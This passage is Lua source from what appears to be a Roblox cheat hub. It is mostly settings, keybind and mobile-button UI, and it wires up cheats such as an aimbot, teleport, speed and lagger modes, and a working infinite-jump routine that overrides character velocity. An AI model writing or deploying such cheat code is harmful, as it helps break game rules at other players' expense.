				TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 303,
			}, choice)
			task.spawn(function()
				local asset = loadPanelBackground(option)
				if asset and choice.Parent then choice.Image = asset end
			end)
			choice.Activated:Connect(function()
				applyPanelBackground(index)
				backgroundPicker.Visible = false
			end)
		end
	end


		local customBackgroundUrl
		local function backgroundUrlChecksum(value)
			local total = 0
			for i = 1, #value do total = (total + string.byte(value, i) * i) % 1000000007 end
			return tostring(total)
		end
		local function addCustomBackgroundUrl()
			local raw = tostring(customBackgroundUrl.Text or ""):gsub("^%s+", ""):gsub("%s+$", "")
			if not raw:match("^https?://") then notify("Paste a direct http(s) image URL"); return end
			savedCustomBackgroundUrl = raw
			local option = {name = "Custom image", url = raw, file = "VYSEHUBCustomBackground_" .. backgroundUrlChecksum(raw) .. ".img"}
			for i, existing in ipairs(panelBackgroundOptions) do
				if existing.url == raw then
					applyPanelBackground(i); notify("Custom background selected")
					if backgroundPicker then backgroundPicker.Visible = false end
					return
				end
			end
			table.insert(panelBackgroundOptions, option)
			local index = #panelBackgroundOptions
			task.spawn(function()
				local asset = loadPanelBackground(option)
				if asset then
					applyPanelBackground(index); notify("Custom background applied")
					if backgroundPicker then backgroundPicker:Destroy(); backgroundPicker = nil end
				else
					table.remove(panelBackgroundOptions, index); notify("Could not load that image URL")
				end
			end)
		end

	local systemPage = createTab("Settings", 4)
	addSection(systemPage, "Window Size & Scale")
		addButton(systemPage, "Panel Background", "SELECT", openPanelBackgroundPicker)
	addButton(systemPage, "Reset StealBar Style", "RESET", function()
		local reset = _G.__VYSEHUBResetStealBar
		if type(reset) == "function" and reset() then notify("StealBar restored to default") else notify("StealBar is unavailable") end
	end)
		local _, customUrlRow = addRow(systemPage, "Custom Image URL")
		customBackgroundUrl = create("TextBox", {
			Size = UDim2.fromOffset(150, 28), LayoutOrder = 1,
			BackgroundColor3 = THEME.field, BackgroundTransparency = 0.12,
			Text = "", PlaceholderText = "Paste image URL to save", ClearTextOnFocus = false,
			TextSize = 10, Font = Enum.Font.FredokaOne, TextColor3 = THEME.text,
			PlaceholderColor3 = Color3.fromRGB(150, 150, 160),
		}, customUrlRow)
		addCorner(customBackgroundUrl, 8); addStroke(customBackgroundUrl, THEME.stroke, 1, 0.4)
		create("UIPadding", { PaddingLeft = UDim.new(0, 7), PaddingRight = UDim.new(0, 7) }, customBackgroundUrl)
		local customApply = create("TextButton", {
			Size = UDim2.fromOffset(64, 28), LayoutOrder = 2,
			BackgroundColor3 = THEME.field, AutoButtonColor = false, Text = "SAVE URL",
			TextSize = 10, Font = Enum.Font.FredokaOne, TextColor3 = THEME.text,
		}, customUrlRow)
		addCorner(customApply, 8); addStroke(customApply, THEME.stroke, 1, 0.4); addPress(customApply)
		customApply.Activated:Connect(addCustomBackgroundUrl)
		if savedCustomBackgroundUrl ~= "" then
			customBackgroundUrl.Text = savedCustomBackgroundUrl
			task.defer(addCustomBackgroundUrl)
		elseif savedBackgroundIndex > 0 and savedBackgroundIndex <= #panelBackgroundOptions then
			task.defer(function() applyPanelBackground(savedBackgroundIndex) end)
		end
	addInput(systemPage, "Width (px)", "sysWindowW", _G["_AwokenHub_UI_W"] or WINDOW_WIDTH, function(v)
		v = math.clamp(math.floor(tonumber(v) or WINDOW_WIDTH), 200, 600)
		_G["_AwokenHub_UI_W"] = v
		local h = Vest.minimized and HEADER_HEIGHT or (_G["_AwokenHub_UI_H"] or WINDOW_HEIGHT)
		main.Size = UDim2.fromOffset(v, h); main.AnchorPoint = Vector2.new(0.5, 0.5); main.Position = UDim2.fromScale(0.5, 0.5)
		pcall(saveConfig)
	end)
	addInput(systemPage, "Height (px)", "sysWindowH", _G["_AwokenHub_UI_H"] or WINDOW_HEIGHT, function(v)
		v = math.clamp(math.floor(tonumber(v) or WINDOW_HEIGHT), 250, 800)
		_G["_AwokenHub_UI_H"] = v
		local w = _G["_AwokenHub_UI_W"] or WINDOW_WIDTH
		if not Vest.minimized then main.Size = UDim2.fromOffset(w, v); main.AnchorPoint = Vector2.new(0.5, 0.5); main.Position = UDim2.fromScale(0.5, 0.5) end
		pcall(saveConfig)
	end)
	addInput(systemPage, "UI Scale (%)", "sysGuiScale", math.floor((tonumber(_G.__VestUserGuiScale) or tonumber(_G.__ExoticGuiScale) or 1) * 100 + 0.5), function(v)
		local scale = math.clamp(math.floor(tonumber(v) or 100), 50, 150) / 100
		_G.__VestUserGuiScale = scale
		if _G.__ExoticApplyGuiScale then _G.__ExoticApplyGuiScale(_G.__VestMobileMode and scale * 0.78 or scale) end
		if mainScale then mainScale.Scale = (fitScale and fitScale() or 1) * scale * (_G.__VestMobileMode and 0.78 or 1) end
		pcall(saveConfig)
	end)
	addSection(systemPage, "Config Sharing")
	local shareCodeLabel
	addButton(systemPage, "Share Config", "SHARE", function()
		Vest.ShareConfig(function(ok, result)
			if ok then shareCodeLabel.Text=result; local clip=setclipboard or toclipboard; if type(clip)=="function" then pcall(clip,result) end; notify("Config code copied: "..result) else notify("Share failed: "..tostring(result)) end
		end)
	end)
	local _, codeRow=addRow(systemPage,"Code (tap to copy)")
	shareCodeLabel=create("TextButton",{Size=UDim2.fromOffset(92,28),LayoutOrder=2,BackgroundColor3=THEME.field,AutoButtonColor=false,Text="vyse-2929",TextSize=11,Font=Enum.Font.FredokaOne,TextColor3=THEME.text},codeRow)
	addCorner(shareCodeLabel,8); addStroke(shareCodeLabel,THEME.stroke,1,0.4)
	shareCodeLabel.MouseButton1Click:Connect(function() local clip=setclipboard or toclipboard; if type(clip)=="function" then pcall(clip,shareCodeLabel.Text); notify("Code copied") end end)
	local _, importRow=addRow(systemPage,"Import Code")
	local importBox=create("TextBox",{Size=UDim2.fromOffset(92,28),LayoutOrder=1,BackgroundColor3=THEME.field,Text="",PlaceholderText="vyse-2929",TextSize=11,Font=Enum.Font.FredokaOne,TextColor3=THEME.text,ClearTextOnFocus=false},importRow)
	addCorner(importBox,8); addStroke(importBox,THEME.stroke,1,0.4)
	local importButton=create("TextButton",{Size=UDim2.fromOffset(64,28),LayoutOrder=2,BackgroundColor3=THEME.field,AutoButtonColor=false,Text="IMPORT",TextSize=10,Font=Enum.Font.FredokaOne,TextColor3=THEME.text},importRow)
	addCorner(importButton,8); addStroke(importButton,THEME.stroke,1,0.4)
	importButton.MouseButton1Click:Connect(function() importButton.Text="..."; Vest.ImportConfig(importBox.Text,function(ok,result) importButton.Text=ok and "DONE" or "FAIL"; if not ok then notify("Import failed: "..tostring(result)) end; task.delay(1.4,function() if importButton.Parent then importButton.Text="IMPORT" end end) end) end)
	addSection(systemPage, "Config")
	addButton(systemPage, "Save Config", "SAVE", function()
		local ok = pcall(function()
			if type(saveConfig) == "function" then saveConfig() end
			if type(_G.__ExoticSaveConfig) == "function" then _G.__ExoticSaveConfig() end
		end)
		notify(ok and "Config saved" or "Save failed")
	end)
	addButton(systemPage, "Reset Config", "RESET", function()
		pcall(function()
			local files = {
				"ExoticHub_UI_Config.txt",
				"ExoticDuelStats.json",
				"VestMobile.json",
				"ExoticMobileButtons.json",
			}
			for _, f in ipairs(files) do
				pcall(function()
					if isfile and isfile(f) and delfile then delfile(f) end
				end)
			end
			if type(toggleStates) == "table" and type(toggleDefaults) == "table" then
				for k, v in pairs(toggleDefaults) do toggleStates[k] = v end
			end
			for _, name in ipairs({"Anti Bat", "Anti Lagger", "Perfect Hit", "Hard Hit", "Aimbot"}) do
				feat(name, false)
			end
			Vest.syncHitRange(_L.setHardHitRange(10))
			_L.changeAimMode("Normal")
			_G["_AwokenHub_UI_W"] = 492
			_G["_AwokenHub_UI_H"] = nil
			_G.__AwokenBackgroundOnButtons = false
			if type(saveConfig) == "function" then pcall(saveConfig) end
		end)
		notify("Config reset — rejoin / re-execute to fully apply")
	end)
	addSection(systemPage, "Session")
	addButton(systemPage, "Unload Script", "UNLOAD", function() Vest.unload() end)
	local keysPage = createTab("Keys", 5)
	addSection(keysPage, "Only Allowed Keybinds")
	addBind(keysPage, "Aimbot", Enum.KeyCode.O, function()
		local handle = Vest.toggles and Vest.toggles.aimbot
		if handle then handle.flip() else vestAimbotToggle(not ts("Aimbot")) end
	end)
	addBind(keysPage, "Drop Brainrot", Enum.KeyCode.B, function()
		local action = FeatureToggles["Drop"]
		if action then pcall(action, "keybind") end
	end)
	addBind(keysPage, "Autoplay", Enum.KeyCode.M, function() feat("Autoplay", not ts("Autoplay")) end)
	addBind(keysPage, "TP Down", Enum.KeyCode.V, function()
		local action = FeatureToggles["TP Down"]
		if action then pcall(action, "keybind") end
	end)
	addBind(keysPage, "Carry Speed", Enum.KeyCode.C, function() feat("Carry Speed", not ts("Carry Speed")) end)
	addBind(keysPage, "Speed Boost", Enum.KeyCode.Q, function() feat("Speed Boost", not ts("Speed Boost")) end)
	addButton(keysPage, "Default Keys", "RESET", function()
		for _, bind in ipairs(Vest.binds) do bind.key = bind.default; bind.refresh() end
		Vest.saveBinds(); notify("Six allowed keybinds reset")
	end)
	addSection(visualsPage, "Mobile Buttons")
	local MOBILE_FILE = "VestHubMobile.json"
	local MOBILE = {
		show = _G.__ExoticRealMobile == true, lock = false, size = 125,
		enabled = {}, positions = {}, buttons = {},
	}
	pcall(function()
		if type(isfile) == "function" and isfile(MOBILE_FILE) then
			local data = game:GetService("HttpService"):JSONDecode(readfile(MOBILE_FILE))
			if type(data) == "table" then
				if type(data.show) == "boolean" then MOBILE.show = data.show end
				if type(data.lock) == "boolean" then MOBILE.lock = data.lock end
				if type(data.enabled) == "table" then MOBILE.enabled = data.enabled end
				if type(data.positions) == "table" then MOBILE.positions = data.positions end
			end
		end
	end)
	MOBILE.size = 96 -- Larger default for better mobile usability; can still be resized in the UI.
	MOBILE.positions = {} -- Reset old left-side coordinates for the new right-side layout.
	local function saveMobile()
		pcall(function()
			writefile(MOBILE_FILE, game:GetService("HttpService"):JSONEncode({
				show = MOBILE.show, lock = MOBILE.lock, size = MOBILE.size,
				enabled = MOBILE.enabled, positions = MOBILE.positions,
			}))
		end)
	end
	local function runAction(name, argument)
		local action = FeatureToggles and FeatureToggles[name]
		if type(action) == "function" then pcall(action, argument) end
	end
		local MOBILE_DEFS = {
			{ id = "drop",        label = "DROP\nBR",       text = "Drop BR",       default = true, press = function() runAction("Drop", "button") end },
			{ id = "autoLeft",    label = "AUTO\nLEFT",     text = "Auto Left",     default = true, press = function() runAction("Auto Left") end },
			{ id = "autoBat",     label = "BAT\nAIMBOT",     text = "Bat Aimbot",    default = true, key = "aimbot" },
			{ id = "autoRight",   label = "AUTO\nRIGHT",    text = "Auto Right",    default = true, press = function() runAction("Auto Right") end },
			{ id = "tpDown",      label = "TP\nDOWN",       text = "TP Down",       default = true, press = function() runAction("TP Down") end },
			{ id = "carry",       label = "CARRY\nSPD",     text = "Carry Speed",   default = true, key = "carrySpeed" },
			{ id = "lagger",      label = "LAGGER\nMODE",   text = "Lagger Mode",   default = true, press = function() runAction("SelectLaggerMode") end },
			{ id = "instaReset",  label = "INSTA\nRESET",   text = "Insta Reset",   default = true, press = function() runAction("Insta Reset") end },
			{ id = "laggerCarry", label = "LAGGER\nCARRY",  text = "Lagger Carry",  default = true, press = function()
				runAction("SelectLaggerMode")
				runAction("Carry Speed")
			end },
		}
	local function mobileEnabled(def)
		local value = MOBILE.enabled[def.id]
		if value == nil then return def.default == true end
		return value == true
	end
	local mobileRoot = create("Frame", {
		Name = "VestMobileButtons", Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
		Active = false, ZIndex = 150, Visible = MOBILE.show,
	}, vestScreenGui)
	local mobileStates = {}
	local function buildMobileButton(def, order)
		local size = math.clamp(math.floor(MOBILE._effectiveSize or MOBILE.size or 112), 56, 140)
		local gap = math.max(10, math.floor(size * 0.10))
		local side = math.max(10, math.floor(size * 0.075))
		local column = (order - 1) % 2
		local row = math.floor((order - 1) / 2)
		local rootWidth = mobileRoot.AbsoluteSize.X
		local rootHeight = mobileRoot.AbsoluteSize.Y
		if rootWidth <= 0 or rootHeight <= 0 then
			local cam = workspace.CurrentCamera
			rootWidth = rootWidth > 0 and rootWidth or (cam and cam.ViewportSize.X or 390)
			rootHeight = rootHeight > 0 and rootHeight or (cam and cam.ViewportSize.Y or 844)
		end
		local totalRows = math.ceil(#MOBILE_DEFS / 2)
		local stackHeight = totalRows * size + math.max(0, totalRows - 1) * gap
		local top = math.max(8, math.floor((rootHeight - stackHeight) / 2))
		local x = rootWidth - side - size - column * (size + gap)
		local position = UDim2.fromOffset(x, top + row * (size + gap))
		if type(saved) == "table" and tonumber(saved[1]) and tonumber(saved[2]) then
			position = UDim2.fromOffset(saved[1], saved[2])
		end
		local button = create("TextButton", {
			Name = "MobileButton_" .. def.id,
			Size = UDim2.fromOffset(size, size), Position = position,
			BackgroundColor3 = Color3.fromRGB(15, 15, 19), BackgroundTransparency = 0.02,
			BorderSizePixel = 0, AutoButtonColor = false,
			Text = def.label, TextSize = math.max(10, math.floor(size * 0.12)),
			Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(250, 250, 252),
			TextWrapped = true, TextYAlignment = Enum.TextYAlignment.Center,
			ZIndex = 151,
		}, mobileRoot)
		addCorner(button, math.floor(size * 0.22))
		local mobileStroke = addStroke(button, Color3.fromRGB(225, 226, 232), 1.25, 0.12)
		local mobileScale = create("UIScale", { Scale = 1 }, button)
		local scale = mobileScale
		button.MouseEnter:Connect(function()
			tween(mobileStroke, { Transparency = 0 }, 0.1)
			tween(button, { BackgroundColor3 = Color3.fromRGB(34, 34, 40) }, 0.1)
		end)
		button.MouseLeave:Connect(function()
			tween(mobileStroke, { Transparency = 0.12 }, 0.12)
			tween(button, { BackgroundColor3 = Color3.fromRGB(15, 15, 19) }, 0.12)
		end)
		local dragInput, dragStart, startPosition, moved
		button.InputBegan:Connect(function(input)
			if input.UserInputType ~= Enum.UserInputType.Touch and input.UserInputType ~= Enum.UserInputType.MouseButton1 then return end
			dragInput, dragStart, startPosition, moved = input, input.Position, button.Position, false
			tween(scale, { Scale = 0.94 })
			input.Changed:Connect(function()
				if input.UserInputState ~= Enum.UserInputState.End then return end
				tween(scale, { Scale = 1 })
				if dragInput ~= input then return end
				dragInput = nil
				if moved then
					MOBILE.positions[def.id] = { button.Position.X.Offset, button.Position.Y.Offset }
					saveMobile()
				elseif def.press then
					def.press()
				else
					local handle = Vest.toggles[def.key]
					if handle then handle.flip() end
				end
			end)
		end)
		track(userInputService.InputChanged:Connect(function(input)
			if not dragInput then return end
			if input ~= dragInput and input.UserInputType ~= Enum.UserInputType.MouseMovement then return end
			local delta = input.Position - dragStart
			if not MOBILE.lock and (moved or delta.Magnitude > 8) then
				moved = true
				button.Position = UDim2.fromOffset(startPosition.X.Offset + delta.X, startPosition.Y.Offset + delta.Y)
			end
		end))
		mobileStates[def.id] = function()
			local handle = def.key and Vest.toggles[def.key]
			local on = handle and handle.get() or false
			button.BackgroundColor3 = on and Color3.fromRGB(47, 47, 54) or Color3.fromRGB(15, 15, 19)
			button.TextColor3 = Color3.fromRGB(255, 255, 255)
			mobileStroke.Color = on and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(205, 206, 214)
		end
		mobileStates[def.id]()
	end
	local function rebuildMobile()
		for _, child in ipairs(mobileRoot:GetChildren()) do child:Destroy() end
		mobileStates = {}
		local order = 0
		for _, def in ipairs(MOBILE_DEFS) do
			if mobileEnabled(def) then
				order = order + 1
				buildMobileButton(def, order)
			end
		end
		mobileRoot.Visible = MOBILE.show
	end
	do
		local elapsed = 0
		track(runService.Heartbeat:Connect(function(dt)
			elapsed = elapsed + dt
			if elapsed < 0.2 or not mobileRoot.Visible then return end
			elapsed = 0
			for _, refresh in pairs(mobileStates) do refresh() end
		end))
	end
	local _, showContainer = addRow(visualsPage, "Show Mobile Buttons")
	createSwitch(showContainer, MOBILE.show, function(state)
		MOBILE.show = state; mobileRoot.Visible = state; saveMobile()
	end)
	local _, lockContainer = addRow(visualsPage, "Lock Buttons")
	createSwitch(lockContainer, MOBILE.lock, function(state) MOBILE.lock = state; saveMobile() end)
	addInput(visualsPage, "Button Size (px)", "mobileButtonSize", MOBILE.size, function(value)
		MOBILE.size = math.clamp(math.floor(value), 56, 140)
		Vest.config.mobileButtonSize = MOBILE.size
		MOBILE.positions = {}
		saveMobile(); rebuildMobile()
	end)
	addButton(visualsPage, "Button Positions", "RESET", function()
		MOBILE.positions = {}; saveMobile(); rebuildMobile(); notify("Button positions reset")
	end)
	for _, def in ipairs(MOBILE_DEFS) do
		local _, container = addRow(visualsPage, "Button: " .. def.text)
		createSwitch(container, mobileEnabled(def), function(state)
			MOBILE.enabled[def.id] = state; saveMobile(); rebuildMobile()
		end)
	end
		rebuildMobile()
		local mobileMode = _G.__VestMobileMode == true or _G.__ExoticRealMobile == true
			_G.__VestApplyMobileMode=function(enabled)
				mobileMode = enabled == true
				_G.__VestMobileMode = mobileMode
				_G.__VestUserGuiScale = tonumber(_G.__VestUserGuiScale) or tonumber(_G.__ExoticGuiScale) or 1
				local viewport = (workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize) or Vector2.new(390, 844)
				local baseW = _G["_AwokenHub_UI_W"] or WINDOW_WIDTH
				local baseH = _G["_AwokenHub_UI_H"] or WINDOW_HEIGHT
				local fit = mobileMode and math.min(0.86, (viewport.X - 24) / math.max(baseW, 1), (viewport.Y - 48) / math.max(baseH, 1)) or 1
				local applied = _G.__VestUserGuiScale * fit
				if _G.__ExoticApplyGuiScale then _G.__ExoticApplyGuiScale(applied) end
				if mainScale then mainScale.Scale = applied end
				if mobileMode or _G.__ExoticRealMobile then
					main.AnchorPoint = Vector2.new(0.5, 0.5)
					main.Position = UDim2.fromScale(0.5, 0.5)
				end
				MOBILE._effectiveSize = (function()
				local base = MOBILE.size or 96
				local platScale = tonumber(_G.__VYSE_MobileBtnScale) or tonumber(MobileButtonScale) or 1
								if mobileMode or _G.__ExoticRealMobile then
					return math.clamp(math.floor(base * platScale * math.clamp(fit * 0.95, 0.75, 1.05)), 64, 160)
				end
				return base
			end)()
				local quickFrame = _G.__ExoticQuickButtonsFrame
				if quickFrame then
					local quickScale = (mobileMode or _G.__ExoticRealMobile) and 1.05 or 1
					for _, node in ipairs(quickFrame:GetDescendants()) do
						if node:IsA("UIScale") and node.Name == "QuickButtonSizeScale" then
							node.Scale = (_G.__ExoticButtonsSize or 1) * quickScale
						end
					end
				end
				rebuildMobile()
			end
		local _,mobileModeContainer=addRow(visualsPage,"Mobile Mode")
		createSwitch(mobileModeContainer,mobileMode,function(state) _G.__VestApplyMobileMode(state); saveMobile() end)
		if mobileMode or _G.__ExoticRealMobile then _G.__VestApplyMobileMode(true) end
	local dragging, dragStart, startPosition
	header.InputBegan:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
		dragging = true; dragStart = input.Position; startPosition = main.Position
		tween(mainScale, { Scale = fitScale() * 1.02 }, MEDIUM)
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then
				dragging = false; tween(mainScale, { Scale = fitScale() }, MEDIUM)
			end
		end)
	end)
	track(userInputService.InputChanged:Connect(function(input)
		if not dragging then return end
		if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
		local delta = input.Position - dragStart
		main.Position = UDim2.new(
			startPosition.X.Scale, startPosition.X.Offset + delta.X,
			startPosition.Y.Scale, startPosition.Y.Offset + delta.Y
		)
	end))
		track(userInputService.InputBegan:Connect(function(input, processed)
			if (processed and not _L.gamepadInputTypes[input.UserInputType]) or Vest.listening then return end
			if not isBindableInput(input) then return end
			for _, bind in ipairs(Vest.binds) do
				if bind.key and bind.key == input.KeyCode then
					local handled = false
					for _, entry in ipairs(Vest.toggleList or {}) do
						if entry.bind == bind then
							local featureName = entry.text
							local featureHandler = FeatureToggles[featureName]
							if not featureHandler then
								for name, handler in pairs(FeatureToggles) do
									if string.lower(tostring(name)) == string.lower(tostring(featureName)) then
										featureHandler = handler
										break
									end
								end
							end
							if featureHandler then
								if featureName == "Drop" then featureHandler("keybind") else featureHandler() end
								handled = true
							end
							break
						end
					end
					if not handled then bind.callback() end
				end
			end
		end))
	track(runService.Heartbeat:Connect(function(dt)
		rimGradient.Rotation = (rimGradient.Rotation + dt * 50) % 360
		logoStroke.Transparency = 0.3 + 0.25 * math.sin(os.clock() * 2.5)
	end))
	selectTab("Speed", true)
	setVisible(true)
	shared.Vest = Vest
	end)()
	_G.__ExoticRegisterThemeRoot(ScreenGui)
	task.spawn(function()
	local blackout = Instance.new("Frame")
	blackout.Size = UDim2.new(1, 0, 1, 0)
	blackout.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	blackout.BackgroundTransparency = 1
	blackout.BorderSizePixel = 0
	blackout.ZIndex = 10000
	blackout.Parent = ScreenGui
	TweenService:Create(blackout, TweenInfo.new(0.08, Enum.EasingStyle.Quad), {BackgroundTransparency = 0.45}):Play()
	task.wait(0.12)
	TweenService:Create(blackout, TweenInfo.new(0.25, Enum.EasingStyle.Quad), {BackgroundTransparency = 1}):Play()
	task.wait(0.3)
	pcall(function() blackout:Destroy() end)
	end)
	;(function()
	local function keyDisplayName(kc)
	if not kc then return "..." end
	return _L.keybindDisplayName(kc)
	end
	local function handleKeyInput(input, gameProcessed)
	if listeningBindBtn and _L.listeningFeature then
	local updatedFeature = _L.listeningFeature
	local boundButton = listeningBindBtn
	local isTouchOrClick = (input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1)
	if isBindableInput(input) or isTouchOrClick or isMouseSideButton(input) then
	if isTouchOrClick or input.KeyCode == Enum.KeyCode.Escape or (_L.isClearKeybindInput(input) and updatedFeature ~= "Toggle UI") then
	FeatureKeybinds[updatedFeature] = nil
	local emptyText = (boundButton.Size.X.Offset == 42 or boundButton:GetAttribute("MiniUIBind")) and "-" or "BIND"
	boundButton.Text = emptyText
	elseif isMouseSideButton(input) then
	local mbName = _L.getMouseButtonBind(input)
	FeatureKeybinds[updatedFeature] = mbName
	boundButton.Text = _L.mouseButtonDisplay[mbName] or mbName
	else
	FeatureKeybinds[updatedFeature] = input.KeyCode
	boundButton.Text = keyDisplayName(input.KeyCode)
	end
	listeningBindBtn = nil
	_L.listeningFeature = nil
	saveConfig()
	if updatedFeature and toggleVisualUpdaters[updatedFeature] then toggleVisualUpdaters[updatedFeature]() end
	local mapped = _featureToggleMap[updatedFeature]
	if mapped and mapped.bindCircle then
	local k = FeatureKeybinds[updatedFeature]
	mapped.bindCircle.Text = k and keyDisplayName(k) or "-"
	end
	return
	end
	end
	if UserInputService:GetFocusedTextBox() then return end
	local function inputMatchesBind(boundKey)
		return boundKey ~= nil and (
			(isBindableInput(input) and input.KeyCode == boundKey)
			or (isMouseSideButton(input) and _L.getMouseButtonBind(input) == boundKey)
		)
	end
	local normalPairKeyMatches = inputMatchesBind(FeatureKeybinds["SelectNormalMode"])
	local laggerPairKeyMatches = inputMatchesBind(FeatureKeybinds["SelectLaggerMode"])
	if normalPairKeyMatches or laggerPairKeyMatches then
		local pairMode
		if normalPairKeyMatches and laggerPairKeyMatches then
			pairMode = (selectedMode == "Lagger" or laggerEnabled) and "Lagger" or "Normal"
		elseif laggerPairKeyMatches then
			pairMode = "Lagger"
		else
			pairMode = "Normal"
		end
		if toggleSpeedPair then toggleSpeedPair(pairMode) end
		return
	end
	local dropKey = FeatureKeybinds["Drop"]
	local dropKeyMatches = dropKey ~= nil and (
	(isBindableInput(input) and input.KeyCode == dropKey)
	or (isMouseSideButton(input) and _L.getMouseButtonBind(input) == dropKey)
	)
	if dropKeyMatches then
	if FeatureToggles["Drop"] then FeatureToggles["Drop"]("keybind") end
	return
	end
	if gameProcessed and not _L.gamepadInputTypes[input.UserInputType] then return end
	if isBindableInput(input) then
	for feat, key in pairs(FeatureKeybinds) do
	if input.KeyCode == key then
	if FeatureToggles[feat] then
	if feat == "Drop" then FeatureToggles[feat]("keybind") else FeatureToggles[feat]() end
	else
	local active = not toggleStates[feat]
	toggleStates[feat] = active
	saveConfig()
	if FeaturePostToggle[feat] then FeaturePostToggle[feat](active) end
	if toggleVisualUpdaters[feat] then toggleVisualUpdaters[feat]() end
	end
	end
	end
	end
	if isMouseSideButton(input) then
	local mbBind = _L.getMouseButtonBind(input)
	for feat, key in pairs(FeatureKeybinds) do
	if key == mbBind then
	if FeatureToggles[feat] then
	if feat == "Drop" then FeatureToggles[feat]("keybind") else FeatureToggles[feat]() end
	else
	local active = not toggleStates[feat]
	toggleStates[feat] = active
	saveConfig()
	if FeaturePostToggle[feat] then FeaturePostToggle[feat](active) end
	if toggleVisualUpdaters[feat] then toggleVisualUpdaters[feat]() end
	end
	end
	end
	end
	end
	_G.__ExoticTrackConn(UserInputService.InputBegan:Connect(handleKeyInput))
	end)()
	;(function()
	local infJumpConn; local held = {}; local hooked = setmetatable({}, { __mode = "k" })
	local function blocked() return UserInputService:GetFocusedTextBox() or _G.dropActive or _G.IsDropping or _G.__ExoticDropActive or toggleStates["TP Bat"] or _G.__ExoticInstaResetBusy end
	local function jumpPower() return math.clamp(tonumber(speedValues and speedValues.InfJumpPower) or 55, 1, 150) end
	local function boost()
		if not toggleStates["Inf Jump"] or blocked() then return end
		local char=Player.Character; local hum=char and char:FindFirstChildOfClass("Humanoid"); local root=char and char:FindFirstChild("HumanoidRootPart")
		if not root or not hum or hum.Health<=0 or root.Anchored or hum.Sit then return end
		pcall(function() root:SetNetworkOwner(Player); hum.Jump=true end)
		local v=root.AssemblyLinearVelocity; root.AssemblyLinearVelocity=Vector3.new(v.X,jumpPower(),v.Z)
	end
	local function press(input) if not held[input] then held[input]=os.clock(); boost() end end
	local function release(input) held[input]=nil end
	_G.__ExoticTrackConn(UserInputService.JumpRequest:Connect(boost))
	_G.__ExoticTrackConn(UserInputService.InputBegan:Connect(function(input) if UserInputService:GetFocusedTextBox() then return end; if input.KeyCode==Enum.KeyCode.Space or input.KeyCode==Enum.KeyCode.ButtonA then press(input) end end))
	_G.__ExoticTrackConn(UserInputService.InputEnded:Connect(release))
	_G.__ExoticTrackConn(UserInputService.WindowFocusReleased:Connect(function() table.clear(held) end))
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function() table.clear(held) end))
	local function bindJumpButton(object)
		if not object:IsA("GuiButton") or object.Name~="JumpButton" or hooked[object] then return end; hooked[object]=true
		object.InputBegan:Connect(function(input) if input.UserInputType==Enum.UserInputType.Touch or input.UserInputType==Enum.UserInputType.MouseButton1 then press(input) end end); object.InputEnded:Connect(release)
	end
	task.defer(function() local gui=Player:FindFirstChild("PlayerGui") or Player:WaitForChild("PlayerGui"); gui.DescendantAdded:Connect(bindJumpButton); for _,o in ipairs(gui:GetDescendants()) do bindJumpButton(o) end end)
	function startInfJump()
		if infJumpConn then infJumpConn:Disconnect() end
		infJumpConn=(RunService.PreSimulation or RunService.Stepped):Connect(function()
			if not toggleStates["Inf Jump"] or string.lower(tostring(_G.__ExoticInfJumpMode or "manual"))~="hold" or blocked() then return end
			local down=false; pcall(function() down=UserInputService:IsKeyDown(Enum.KeyCode.Space) end); if not down then for _ in pairs(held) do down=true; break end end; if down then boost() end
		end); _G.__ExoticTrackConn(infJumpConn)
	end
	function stopInfJump() if infJumpConn then infJumpConn:Disconnect(); infJumpConn=nil end; table.clear(held) end
	_G.__ExoticTrackStopper(stopInfJump)
	FeaturePostToggle["Inf Jump"]=function(active) if active then startInfJump() else stopInfJump() end end
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect(function() if toggleStates["Inf Jump"] and not infJumpConn then startInfJump() elseif not toggleStates["Inf Jump"] and infJumpConn then stopInfJump() end end))
	if toggleStates["Inf Jump"] then startInfJump() end
	end)()
	do
_G.ExoticFonts = _G.ExoticFonts or {}
_G.ExoticFonts.orig = _G.ExoticFonts.orig or {}
_G.ExoticFonts.conns = _G.ExoticFonts.conns or {}
_G.ExoticFonts.size = _G.ExoticFonts.size or {}
_G.ExoticFontChoice = _G.ExoticFontChoice or "Starborn"
_G.ExoticFonts.WEIGHT_LABEL = {
  Thin = "Thin", ExtraLight = "ExLight", Light = "Light", Regular = "",
  Medium = "Medium", SemiBold = "SemiBold", Bold = "Bold",
  ExtraBold = "ExBold", Heavy = "Heavy",
}
function _G.ExoticFonts.list()
  local F = _G.ExoticFonts
  if F.cache then return F.cache end
  local out = {{ key = "Default", label = "Default", font = nil }}
  if F.starborn then
    out[#out + 1] = { key = "Starborn", label = "Starborn", font = F.starborn }
  end
  local seen, families = {}, {}
  for _, item in ipairs(Enum.Font:GetEnumItems()) do
    if item.Name ~= "Unknown" then
      local ok, f = pcall(function() return Font.fromEnum(item) end)
      if ok and f and f.Family and not seen[f.Family] then
        seen[f.Family] = true
        local nice = tostring(f.Family):match("([^/\\]+)%.json$")
                  or tostring(f.Family):match("([^/\\]+)$")
                  or item.Name
        families[#families + 1] = { family = f.Family, nice = nice }
      end
    end
  end
  for _, fam in ipairs(families) do
    for _, w in ipairs(Enum.FontWeight:GetEnumItems()) do
      for _, italic in ipairs({false, true}) do
        local ok, f = pcall(function()
          return Font.new(fam.family, w,
            italic and Enum.FontStyle.Italic or Enum.FontStyle.Normal)
        end)
        if ok and f then
          local wl = F.WEIGHT_LABEL[w.Name] or w.Name
          local label = fam.nice
          if wl ~= "" then label = label .. " " .. wl end
          if italic then label = label .. " Italic" end
          out[#out + 1] = {
            key = fam.family .. "|" .. w.Name .. "|" .. (italic and "i" or "n"),
            label = label,
            font = f,
          }
        end
      end
    end
  end
  F.cache = out
  return out
end
function _G.ExoticFonts.byKey(key)
  if key == "Starborn" and _G.ExoticFonts.starborn then
